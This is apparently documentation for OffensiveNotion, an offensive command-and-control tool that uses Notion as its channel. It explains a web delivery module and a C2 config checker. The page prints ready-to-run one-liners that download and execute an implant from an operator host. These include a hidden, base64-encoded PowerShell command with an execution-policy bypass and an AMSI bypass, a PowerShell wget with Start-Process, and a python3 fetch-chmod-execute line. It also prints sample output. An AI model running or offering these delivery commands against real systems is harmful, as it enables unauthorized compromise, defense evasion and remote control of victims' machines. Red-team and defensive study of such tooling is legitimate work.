Other information about OffensiveNotion that you may find useful.

## Web Delivery
Inspired by Metasploit Framework's `web_delivery` module, OffensiveNotion has a lightweight web delivery module of its own. You can start it by using the `main.py` script when building your agent. Once the agent has finished compiling, it is served out using a simple Flask server and provides a convenient one-liner for download and execution on the target based on your provided parameters.

### Usage
Web delivery uses the following parameters which can be seen in the help message for `main.py`:

```
...

  -w, --webdelivery     Start a web delivery server to host and deliver your
                        agent. Provides convenient one liners to run on the
                        target.
  -m {powershell,wget-linux,wget-psh,python-linux,python-windows}, --method {powershell,wget-linux,wget-psh,python-linux,python-windows}
                        Method of web delivery
  -ip HOSTIP, --hostIP HOSTIP
                        Web server host IP.
  -p PORT, --port PORT  Web server host port.
```
### Methods for Delivery
* `powershell`: Creates a base64 encoded PowerShell one-liner that includes an AMSI bypass. Also prompts to input a custom AMSI bypass if you have one on hand.
* `wget-linux`: Creates a simple bash one-liner to download and execute the agent via `wget`.
* `wget-psh`: Creates a one-liner that uses the PowerShell `wget` cmdlet, which is a short-hand version of Invoke-WebRequest. This method does not include an AMSI bypass. 
* `python-linux`: Creates a python3 one-liner to download and exec() the agent.
* `python-windows`: Creates a python3 one-liner to download and exec() the agent.

### Examples
Use the `powershell` method to build and serve a Windows agent on port 8080. Note that it prompts you to input your favorite AMSI bypass:
```
husky@ubuntu:~/Desktop/OffensiveNotion$ sudo python3 main.py -o windows -b release -w -m powershell -ip 10.10.1.130 -p 8080
[*] Checking Docker...
[+] Docker is installed!
...[snip]...
[*] Copying agent
[*] Generating payload
[!] Enter your favorite AMSI bypass. Leave blank for a default > [...enter or leave blank...]

[!] Run this on the target host:
[*] powershell.exe -nop -w hidden -ep bypass -e JABRAGYAbAB0AEcATQBmAGkAPQAkAG4AdQBsAGwAOwAkAGcAdAB......

 * Running on http://10.10.1.130:8080/ (Press CTRL+C to quit)
```
Use the `psh-wget` method to build and serve an agent on port 80:
```
husky@ubuntu:~/Desktop/OffensiveNotion$ sudo python3 main.py -b release -o windows -w -m wget-psh -ip 10.10.1.130 -p 80
[*] Checking Docker...
[+] Docker is installed!
...[snip]...
[*] Generating payload
[!] Run this on the target host:
[*] wget http://10.10.1.130:80/Enjkg2Of -usebasicparsing -o 3mC94ScA;  Start-Process -FilePath .\3mC94ScA -Wait -NoNewWindow

 * Running on http://10.10.1.130:80/ (Press CTRL+C to quit)
```
Use the `python-linux` method to build and serve a Linux agent on port 80:
```
husky@ubuntu:~/Desktop/OffensiveNotion$ sudo python3 main.py -b release -o linux -w -m python-linux -ip 10.10.1.130 -p 80
[*] Checking Docker...
[+] Docker is installed!
...[snip]...
[*] Generating payload
[!] Run this on the target host:
[*] python3 -c 'import urllib.request; import os; import stat; url = "http://10.10.1.130:80/pkZJ1XgI"; filename = "/tmp/ATzP9bkP"; urllib.request.urlretrieve(url, filename); st = os.stat(filename); os.chmod(filename, st.st_mode | stat.S_IEXEC);os.system(filename)'

 * Running on http://10.10.1.130:80/ (Press CTRL+C to quit)
```

## C2 Linter
Ok, it's not _really_ a linter like the one in Cobalt Strike, but it will help you troubleshoot if your agent isn't working.

Runs a check to ensure the API key and Parent Page ID can check in successfully.

### Usage
This is invoked from `main.py` with the following flag:
```
  -c, --c2lint          C2 linter. Checks your C2 config by creating a test page on your Listener.
```
### Example
```
husky@ubuntu:~/Desktop/OffensiveNotion$ sudo python3 main.py -b release -o windows --c2lint -w -m powershell -ip 10.10.1.130 -p 8080
[*] Checking Docker...
[+] Docker is installed!
[*] Checking config file...
[+] Config file located!
[*] Your configs are: 
    [*] SLEEP: 5
    [*] JITTER: 0
    [*] API_KEY: [REDACTED]
    [*] PARENT_PAGE_ID: [...]
    [*] LOG_LEVEL: 0
[*] Checking your C2 configs...
[*] POSTing to the Notion API...
[*] Status code: 200
[+] C2 check passed! Check your Notion notebook for a C2_LINT_TEST page.
```
![image](https://user-images.githubusercontent.com/57866415/155321991-3e504358-eb2a-41db-a92b-e086c37cba07.png)

